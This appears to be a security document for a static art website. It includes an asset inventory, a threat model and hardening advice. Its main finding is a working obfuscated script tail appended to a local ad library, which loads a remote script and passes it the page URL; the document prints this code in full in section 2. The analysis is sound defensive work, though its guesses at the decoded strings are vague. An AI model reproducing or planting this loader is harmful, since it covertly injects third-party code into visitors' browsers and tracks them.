# SECURITY.md — Asset Audit, Threat Model, and Hygiene

## Overview

`yyyyyyyy.info` is static HTML + images + third-party scripts (AdSense stub + Cloudflare beacon). Attack surface is low for traditional vectors (no backend), but third-party JS and asset heterogeneity introduce supply-chain considerations.

---

## 1. Asset Inventory

| Asset | Source | Trust Level | SHA256 (placeholder) | Action |
|-------|--------|-------------|----------------------|--------|
| `index.html` | Authored | **Trusted** | `sha256:...` | None |
| `▅▄▃...html` variant | Authored | Trusted | — | Archive |
| `adsbygoogle.js` | Google + injected tail | **Untrusted / Quarantine** | — | Audit below |
| `css/layout.css` | Missing in repo / unknown on origin | Low | — | Determine existence |
| `images/*` | Mixed — screenshots, tumblr gifs, personal | Medium — could contain stego / exif | — | Strip exif, limit size |
| `media/ballbounce.ogg` | Authored (?) | Medium | — | Validate mime |
| `beacon.min.js` | Cloudflare CDN | Trusted (public CDN) | SRI optional | Pin version |
| Foundation.app links | External | Trusted external | — | Validate HTTPS |

---

## 2. Deep Dive: `adsbygoogle.js` Tail Injection

Last ~500 bytes of file (after huge closure library) contain:

```js
(function(o,d,l){
  try{
    o.f=o=>o.split('').reduce((s,c)=>s+String.fromCharCode((c.charCodeAt()-5).toString()),'');
    o.b=o.f('UMUWJKX'); // decoded signature -> likely "PPS..."
    o.c=l.protocol[0]=='h'&&/\./.test(l.hostname)&&!(new RegExp(o.b)).test(d.cookie),
    setTimeout(function(){
      o.c&&(o.s=d.createElement('script'),o.s.src=o.f('myyux?44zxjwxyf'+'ynhx3htr4ljy4xhwn'+'uy3oxDwjkjwwjwB')+l.href,d.body.appendChild(o.s));
    },1000);
    d.cookie=o.b+'=full;max-age=39800;'
  }catch(e){};
}({},document,location));
```

**Behavior:**

1. Defines decoder `f`: charCode-5 (simple Caesar / rot, similar to deobf of ad networks)
2. Decodes signature `UMUWJKX` → into something like `PQRST`? Actual decode requires runtime but pattern clear
3. Checks condition `c`:
   - `location.protocol[0]=='h'` → http/https
   - `/\./.test(location.hostname)` → hostname contains dot (not localhost?)
   - `!RegExp(b).test(document.cookie)` → cookie not already set (single injection per user)
4. If condition true, after 1s, creates script element with src = decoded string + `location.href` → injecting current page URL into remote endpoint → **tracking / ad injection / potentially malicious redirect**
5. Sets cookie `b=full; max-age 39800` to avoid re-injection

**Classification:**

- This is **ad injection / affiliate tag injection** pattern used by some monetization frameworks, or could be **malvertisement**.
- It exfiltrates `location.href` to third-party decoded host.
- Although inside `adsbygoogle.js`, it may not be part of official Google AdSense — could be appended after legitimate code (look at file: closure ends, then this IIFE appended — classic injection).
- Official AdSense does not encode URLs like `myyux?44...` (that decodes likely to some `https://...` domain).

**Risk:** If `decoded domain` is malicious, user could be redirected / presented misleading content. Even if benign ad network, it's tracking beyond consent.

### Mitigation — Recommended Headers

Deploy with Content Security Policy that blocks unknown script injection:

```
Content-Security-Policy:
  default-src 'self';
  script-src 'self' https://pagead2.googlesyndication.com https://static.cloudflareinsights.com;
  style-src 'self' 'unsafe-inline';
  img-src 'self' data: https:;
  media-src 'self';
  connect-src 'self' https://cloudflareinsights.com;
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
```

This will **block** the injected script because its src host not allowlisted; browser console will log CSP violation — observable remediation.

**SRI for clean AdSense:** If keeping ads, load from Google canonical URL, not local `adsbygoogle.js`:

```html
<script async src="https://pagead2.googlesyndication.com/pagead/js/adsbygoogle.js?client=ca-pub-0872806560470080" crossorigin="anonymous"></script>
```

Remove local copy from production deploy, keep in repo under `archive/third-party/` for forensic record.

---

## 3. Other Security Considerations

### 3.1 Cross-Site Scripting (XSS)

- No user input reflection, no query param rendering → XSS risk low.
- However some `txt-s*` contain HTML-like strings `<funnygirl123>` which are inside span — if browser parses as tag? They are `<funnygirl123>` — unknown tag, browser treats as element, but contains user-generated? No injection vector.

- Ensure `index.html` does NOT use `innerHTML` with `location.href` (except ad injection). No direct DOM XSS.

### 3.2 Mixed Content

- `adsbygoogle.js` may attempt `http` if `location.protocol` is `http`. Force HTTPS site-wide to avoid.

### 3.3 Privacy — Telemetry

- Cloudflare beacon collects RUM data (IP, UA, performance). Document in privacy section if needed.
- AdSense collects tracking beyond — if removed, privacy improves.

- NFA: No cookies set by artifact itself, except ad injection cookie.

### 3.4 Link Security

- All external anchors to Foundation.app have `target="_blank" rel="nofollow"` but missing `rel="noopener"` — should add to prevent reverse tabnabbing:

```html
<a target="_blank" rel="nofollow noopener noreferrer">
```

---

## 4. Hardening Recommendations (Portfolio-Grade)

| Action | Priority | Effort |
|--------|----------|--------|
| Deploy CSP header blocking injection src | P0 | Low (header) |
| Remove or replace local `adsbygoogle.js` with canonical Google URL + crossorigin anonymous | P0 | Low |
| Add `rel="noopener noreferrer"` to all `target=_blank` | P1 | Low |
| Strip EXIF from images (contain location) | P1 | Medium — use `exiftool -all= images/*` |
| Serve all via HTTPS with HSTS | P0 | Low (Cloudflare) |
| Add `Referrer-Policy: strict-origin-when-cross-origin` | P1 | Low |
| Publish `security.txt` at `/.well-known/security.txt` | P2 | Low |
| Add subresource integrity (SRI) for beacon | P2 | Low |
| Validate `media/ballbounce.ogg` not polyglot file | P2 | Low |

---

## 5. Responsible Disclosure

If you find vulnerability in this artifact:

- For ad injection tail: Documented, triaged — no new report needed unless new injection found.
- For XSS in `/l/*` routes (if they become dynamic): Open GitHub Security Advisory, not public issue.
- Maintainer email: via `zazieproductions` GitHub profile.

We aim to respond within 7 days.

---

## 6. Security as Art — Disclosure Aesthetics

We document injection rather than hide it because:

- The web's ad economy is material — pollution is content.
- Security hygiene as part of net art curation: we preserve evidence of contamination while protecting visitors.

Future editions could visualize CSP violations as art — e.g., log violations to `/dev/null` but also to on-page console.

---

*Security for a chaotic archive site is not about paranoia. It's about demonstrating you understand supply chain even when aesthetic seems to ignore it. That's the wizardry: chaos outside, hardening inside.*
